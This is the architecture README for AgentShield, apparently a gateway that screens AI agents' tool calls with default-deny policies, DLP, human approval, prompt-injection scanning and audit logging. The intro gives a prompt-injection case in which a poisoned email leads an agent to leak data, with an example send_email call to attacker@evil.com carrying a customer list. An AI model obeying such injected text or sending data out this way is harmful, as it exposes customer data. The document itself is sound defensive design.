# AgentShield architecture

## The idea in one paragraph

AI agents act through tools (send email, issue refund, query the CRM). Attacks
come **in** through tool results (a poisoned email tells the agent to leak
data) and damage goes **out** through tool arguments
(`send_email(to="attacker@evil.com", body=<customer list>)`). AgentShield sits
on the tool path, so one gateway sees both directions. The agent never holds
real tool credentials; it only holds an AgentShield API key.

## Components

```
                    ┌──────────────────────── AgentShield ────────────────────────┐
 AI agent ─────────►│ FastAPI gateway (backend/, port 8700)                       │──► Tools
 Bearer as_...      │   8-step pipeline · policy files · red-team runner          │    (mock services in
                    │                                │                            │     backend/app/tools)
 Operator ─────────►│ Dashboard (frontend/, React)   │  SQLite (dev) / Postgres   │
 browser :5180/8780 │   /api/* proxied to gateway ───┘  (agents, policies, audit, │
                    │                                    approvals, tool pins)    │
                    └─────────────────────────────────────────────────────────────┘
                                  │ optional
                                  ▼
                            Slack webhook (owner alerts)
```

## Request pipeline (one tool call)

```
 Agent ──POST /v1/tools/call──►  AgentShield gateway  ──►  Tools (CRM, email, refunds, tickets, web, devops)
                                 1 Authenticate
                                 2 Circuit breaker
                                 3 Policy engine (YAML, default-deny)
                                 4 Argument guard (DLP)
                                   ── session taint check ──
                                 5 Approval gate (human in the loop)
                                 6 Execute tool (tool-description pin checked first)
                                 7 Result guard (prompt-injection scan + spotlighting)
                                 8 Audit log (SHA-256 hash chain)
 Agent ◄── result wrapped in <untrusted_data> ──┘
```

All paths are relative to `backend/app/`.

| Step | Code | Outcome |
|---|---|---|
| 1 Authenticate | `gateway/auth.py`, `core/security.py` | API key → agent, owner, tier; 401 otherwise |
| 2 Circuit breaker | `gateway/breaker.py` | frozen agent → blocked; shows `closed (n/limit)`; trips after a block |
| 3 Policy engine | `gateway/policy.py`, `schemas/policy.py` | allow / deny / needs approval; may cap rows |
| 4 Argument guard | `gateway/guards/dlp.py`, `core/checksums.py` | PII, secrets, exfiltration patterns → blocked |
| (taint) | `gateway/taint.py` | flagged session → outbound calls need approval or are denied |
| 5 Approval gate | `gateway/approvals.py` | high-risk → `pending_approval` (`ap_...`), expires after 30 min |
| 6 Execute | `gateway/pins.py`, `tools/registry.py`, `tools/handlers.py` | changed description → blocked (`tool_pin`); else run the tool |
| 7 Result guard | `gateway/guards/injection.py`, `gateway/spotlight.py` | score, flag (≥ 0.5), quarantine (≥ 0.97), wrap in `<untrusted_data>` |
| 8 Audit | `gateway/audit.py` | hash-chained record of the decision and every step |

The orchestration of all steps lives in `gateway/pipeline.py`; step names
and numbers are fixed in `gateway/steps.py`. Owner alerts (flagged
injection, approval needed, agent frozen) go through `gateway/notifier.py`
(WARNING log, plus Slack if `AGENTSHIELD_SLACK_WEBHOOK_URL` is set).

The response always contains the decision, the deciding layer, the reasons
and all 8 steps. The decision's layer is the **first** layer that failed;
DLP still runs after a policy deny so the replay shows every reason. The
policy simulator (`POST /v1/policy/simulate`) runs the same steps 2 to 5
code path in dry-run mode.

Exact request and response shapes: [api-contract.md](api-contract.md).
Step-by-step developer notes: [../backend/README.md](../backend/README.md).

## Data stores

| Store | Used for |
|---|---|
| SQLite (local dev, tests) / PostgreSQL 16 (Docker) | agents, policy versions, audit chain, approvals, tool pins (`db/models.py`) |
| In-process memory | mock tool data (`tools/mock_data.py`), rate-limit windows, tool registry (Redis is a planned upgrade for rate limits) |
| `backend/redteam/reports/latest.json` | latest red-team report (gitignored) |

Tables are created with `create_all` at start-up; Alembic migrations are
planned.

## Dashboard

React 18 + Vite + TypeScript + Tailwind in `frontend/`. Six screens:
Overview, Session replay, Approvals, Agents & policies, Red-team & evals,
Architecture. It calls only relative `/api/*` URLs; the Vite dev server
(port 5180) or nginx in Docker (port 8780) proxies them to the gateway.
Details: [../frontend/README.md](../frontend/README.md).

## Modules and status

| # | Module | Status | Main code |
|---|---|---|---|
| M1 | Mock services + demo attack scenario | **Done** (scripted demo agent; a real LLM agent loop is planned) | `tools/`, `../demo_agent/run_scenario.py` |
| M2 | Gateway core + agent registry | **Done** | `gateway/pipeline.py`, `gateway/auth.py`, `api/routes/agents.py` |
| M3 | YAML policy engine | **Done** (OPA/Rego comparison and token budgets planned) | `gateway/policy.py`, `schemas/policy.py`, `../policies/` |
| M4 | Injection guard | **Partly done**: rules, hidden-text reveal, spotlighting, quarantine, taint; classifier hook exists but no model is trained or evaluated; LLM judge is an interface only | `gateway/guards/injection.py`, `gateway/spotlight.py`, `gateway/taint.py` |
| M5 | DLP guard | **Done** with regex + checksum detectors (Presidio planned) | `gateway/guards/dlp.py` |
| M6 | Human approval gate | **Done** in the dashboard; Slack gets alerts only (Approve/Deny buttons planned) | `gateway/approvals.py`, `api/routes/approvals.py` |
| M7 | Circuit breaker + kill switch | **Done** | `gateway/breaker.py` |
| M8 | Hash-chained audit log + session replay | **Done** (external anchoring of the chain head planned) | `gateway/audit.py`, `api/routes/sessions.py` |
| M9 | Dashboard | **Done** (6 screens) | `frontend/src/` |
| M10 | Red-team suite + ablation runner + CI gate | **Done** for the custom suite (29 attacks, 22 benign, 44 injection samples); AgentDojo / InjecAgent and a load test planned | `../redteam/`, `.github/workflows/ci.yml` |
| M11 | MCP proxy mode | **Started**: tool-description pinning done; the proxy itself is planned | `gateway/pins.py` |
| – | Packaging | Dockerfiles and docker-compose written (not yet built on the dev machine); CI done; cloud deployment planned | `Dockerfile`s, `docker-compose.yml` |

## Additions beyond the original plan

| Addition | What it does | Code |
|---|---|---|
| **Session taint tracking** | once a tool result in a session is flagged as injection, outbound (`external_comm`) tools in that session follow `taint.on_flagged_result`: `require_approval` (default), `deny` or `off`. With the approval gate disabled, taint fails closed (blocks). This breaks the lethal trifecta at run time, not only on paper. | `gateway/taint.py` |
| **Lethal-trifecta analyser** | each tool declares capabilities (`private_data`, `untrusted_input`, `external_comm`, plus `financial`, `destructive`); every agent gets a 0 to 3 score from its policy's tools, shown on the Overview and Agents screens | `tools/registry.py` (`compute_trifecta`) |
| **Tool-description pinning (rug-pull detection)** | SHA-256 of each description pinned on first start; a changed description blocks the tool until re-pinned; `POST /v1/dev/tools/{name}/tamper` simulates a rug pull in dev/test | `gateway/pins.py`, `seed.py` |
| **Policy simulator** | dry-run a tool call against an agent's policy (steps 2 to 5) without executing it or using up the rate limit | `gateway/pipeline.py` (`simulate`), `api/routes/policy.py` |
| **Monitor (shadow) mode** | `AGENTSHIELD_ENFORCEMENT_MODE=monitor` records what *would* have been blocked (`[monitor] would block: ...`) without blocking, for safe roll-out. A frozen agent is still blocked. | `gateway/pipeline.py` |
| **Ablation runner** | the red-team suite runs once per layer configuration and reports ASR / utility / FPR / p95 latency per row, plus detector precision / recall / F1; `--max-asr 0` is the CI gate | `../redteam/runner.py` |

## Security design rules

- **Default deny.** Anything not allowed by a policy is blocked.
- **Fail closed.** Unknown tools, unparseable amounts, expired approvals and
  taint without an approval gate all end in "no".
- **The kill switch always wins**, in every mode and toggle combination.
- **No secrets or PII in logs.** DLP reports types and counts, keys are shown
  by prefix only.
- **Untrusted text stays text**, both for the agent (spotlighting) and in the
  dashboard (no `innerHTML`).

Threats, mitigations and residual risks: [threat_model.md](threat_model.md).
